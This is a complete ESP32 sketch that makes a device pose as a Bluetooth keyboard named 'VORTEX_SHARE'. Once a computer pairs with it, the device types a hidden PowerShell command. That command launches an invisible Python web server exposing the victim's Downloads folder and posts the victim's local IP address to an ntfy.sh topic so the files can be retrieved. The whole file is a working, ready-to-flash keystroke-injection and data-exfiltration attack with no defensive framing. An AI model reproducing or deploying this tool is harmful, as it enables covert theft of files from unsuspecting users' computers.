#include <dummy.h>

#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include <dummy.h>
#include <BleKeyboard.h>
#include <WiFi.h>        
#include <BLESecurity.h> 

BleKeyboard bleKeyboard("VORTEX_SHARE", "VORTEX_LABS", 100);

bool payloadSent = false; 
unsigned long connectTime = 0;
bool isTimerActive = false; 

// The Human-Like Typing Function (Smooth & Glitch-Free)
void typeText(String text) {
  for(int i = 0; i < text.length(); i++) {
    bleKeyboard.print(text[i]);
    delay(20); 
  }
}

void pressEnter() {
  bleKeyboard.write(KEY_RETURN);
  delay(1000); 
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_OFF); 
  bleKeyboard.begin();

  BLESecurity *pSecurity = new BLESecurity();
  pSecurity->setAuthenticationMode(ESP_LE_AUTH_REQ_SC_BOND); 
  pSecurity->setCapability(ESP_IO_CAP_NONE);                 
  pSecurity->setInitEncryptionKey(ESP_BLE_ENC_KEY_MASK | ESP_BLE_ID_KEY_MASK);
  
  Serial.println("VORTEX Ghost Exfiltration Ready...");
}

void loop() {
  if (bleKeyboard.isConnected()) {
    
    // STEP 1: START 8-SECOND COUNTDOWN
    if (!isTimerActive && !payloadSent) {
      Serial.println("🎯 TARGET CONNECTED! Starting 8-second timer...");
      connectTime = millis(); 
      isTimerActive = true;
    }

    // STEP 2: FIRE THE PAYLOAD
    if (isTimerActive && !payloadSent && (millis() - connectTime > 8000)) {
      Serial.println("🚀 INJECTING 100% TASKBAR-REMOVED PAYLOAD...");
      delay(500); 

      // Open Run dialog (Win + R)
      bleKeyboard.press(KEY_LEFT_GUI); 
      bleKeyboard.press('r');
      delay(100); 
      bleKeyboard.releaseAll();
      delay(800); 

      // 🚨 THE MASTER GHOST ONE-LINER
      // 'powershell -w h' = Main window is completely hidden.
      // 'start python ... -win h' = Python server is explicitly hidden from taskbar!
      typeText("powershell -w h -c \"cd ~\\downloads; start python '-m http.server 8000' -win h; $i=(Get-NetIPConfiguration|? IPv4DefaultGateway).IPv4Address.IPAddress; irm https://ntfy.sh/vortex_secre_123 -Method Post -Body 'VORTEX ALIVE. IP: http://'+$i+':8000'\"");
      
      pressEnter();

      Serial.println("✅ PAYLOAD DEPLOYED SAFELY! INVISIBLE SERVER RUNNING.");
      payloadSent = true; 
    }
  } else {
    // Reset if target disconnects
    if (isTimerActive || payloadSent) {
      payloadSent = false;
      isTimerActive = false;
      delay(500);
    }
  }
  
  delay(10); 
}